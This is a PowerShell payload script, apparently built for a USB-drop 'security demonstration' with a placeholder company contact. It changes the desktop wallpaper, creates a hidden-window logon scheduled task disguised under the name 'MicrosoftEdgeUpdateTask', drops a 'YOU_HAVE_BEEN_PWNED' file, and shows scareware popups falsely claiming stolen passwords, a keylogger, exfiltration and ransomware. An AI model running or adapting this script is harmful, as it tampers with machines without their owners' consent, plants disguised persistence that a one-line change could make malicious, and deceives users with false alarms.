 # Generate compromised wallpaper
  Add-Type -AssemblyName System.Drawing
  $bmp = New-Object System.Drawing.Bitmap(1920, 1080)
  $g = [System.Drawing.Graphics]::FromImage($bmp)
  $g.FillRectangle([System.Drawing.Brushes]::Black, 0, 0, 1920, 1080)
  $fnt = New-Object System.Drawing.Font("Courier New", 52, [System.Drawing.FontStyle]::Bold)
  $red = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::Red)
  $g.DrawString("THIS MACHINE HAS BEEN COMPROMISED", $fnt, $red, 150, 460)
  $img = "$env:TEMP\compromised.bmp"
  $bmp.Save($img)
  $g.Dispose(); $bmp.Dispose()

  # Set wallpaper
  Add-Type @"
  using System.Runtime.InteropServices;
  public class WP {
      [DllImport("user32.dll",CharSet=CharSet.Auto)]
      public static extern bool SystemParametersInfo(int a,int b,string c,int d);
  }
"@
  [WP]::SystemParametersInfo(20, 0, $img, 3)

  # Add persistence (scheduled task - no admin needed)
  schtasks /create /tn "MicrosoftEdgeUpdateTask" /tr "powershell -w h -NonI -c exit" /sc onlogon /f 2>$null

  # Drop file on desktop
  $msg = "*** THIS MACHINE HAS BEEN COMPROMISED ***`n`n" +
         "A USB device was connected to this machine.`n`n" +
         "In a real attack the following would have occurred:`n`n" +
         "  - All saved browser passwords stolen`n" +
         "  - All WiFi credentials stolen`n" +
         "  - Ransomware deployed across the network`n" +
         "  - Backdoor installed for persistent remote access`n" +
         "  - All files accessible to the attacker`n`n" +
         "This was a controlled security demonstration.`n" +
         "Contact [YOUR COMPANY] to protect your business."
  $desktop = [Environment]::GetFolderPath('Desktop')
  $msg | Out-File "$desktop\YOU_HAVE_BEEN_PWNED.txt" -Encoding UTF8

  # Popup sequence - all spawn at once in random positions
  Add-Type -AssemblyName System.Windows.Forms

  $popups = @(
      "Scanning system for credentials...",
      "Found 47 saved browser passwords",
      "Found 3 saved WiFi networks",
      "Keylogger installed successfully",
      "Establishing remote connection...",
      "Connection established - attacker has full access",
      "Exfiltrating files... 2.3GB transferred",
      "Ransomware payload ready to deploy"
  )

  $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
  $script:openCount = $popups.Count

  foreach ($msg in $popups) {
      $form = New-Object System.Windows.Forms.Form
      $form.Text = "ATTACK IN PROGRESS"
      $form.Size = New-Object System.Drawing.Size(400, 150)
      $form.StartPosition = "Manual"
      $form.TopMost = $true
      $form.FormBorderStyle = "FixedDialog"
      $form.MaximizeBox = $false
      $form.MinimizeBox = $false

      $x = Get-Random -Minimum 0 -Maximum ($screen.Width - 400)
      $y = Get-Random -Minimum 0 -Maximum ($screen.Height - 150)
      $form.Location = New-Object System.Drawing.Point($x, $y)

      $label = New-Object System.Windows.Forms.Label
      $label.Text = $msg
      $label.AutoSize = $false
      $label.Size = New-Object System.Drawing.Size(360, 50)
      $label.Location = New-Object System.Drawing.Point(10, 10)
      $label.Font = New-Object System.Drawing.Font("Arial", 10)

      $btn = New-Object System.Windows.Forms.Button
      $btn.Text = "OK"
      $btn.Location = New-Object System.Drawing.Point(160, 70)
      $btn.Add_Click({
          $script:openCount--
          $this.FindForm().Close()
          if ($script:openCount -le 0) {
              [System.Windows.Forms.Application]::ExitThread()
          }
      })

      $form.Controls.Add($label)
      $form.Controls.Add($btn)
      $form.Show()
  }

  [System.Windows.Forms.Application]::Run()

  # Final popup
  [System.Windows.Forms.MessageBox]::Show(
      "THIS MACHINE HAS BEEN COMPROMISED`n`nA USB device plugged in less than 60 seconds ago has:`n`n  [+] Modified system settings`n  [+] Installed a backdoor`n  [+] Could have stolen all your data`n  [+] Could have deployed
  ransomware`n`nThis was a security demonstration.`nContact [YOUR COMPANY] to discuss USB security.",
      "SECURITY ALERT - YOU HAVE BEEN COMPROMISED",
      [System.Windows.Forms.MessageBoxButtons]::OK,
      [System.Windows.Forms.MessageBoxIcon]::Error
  )
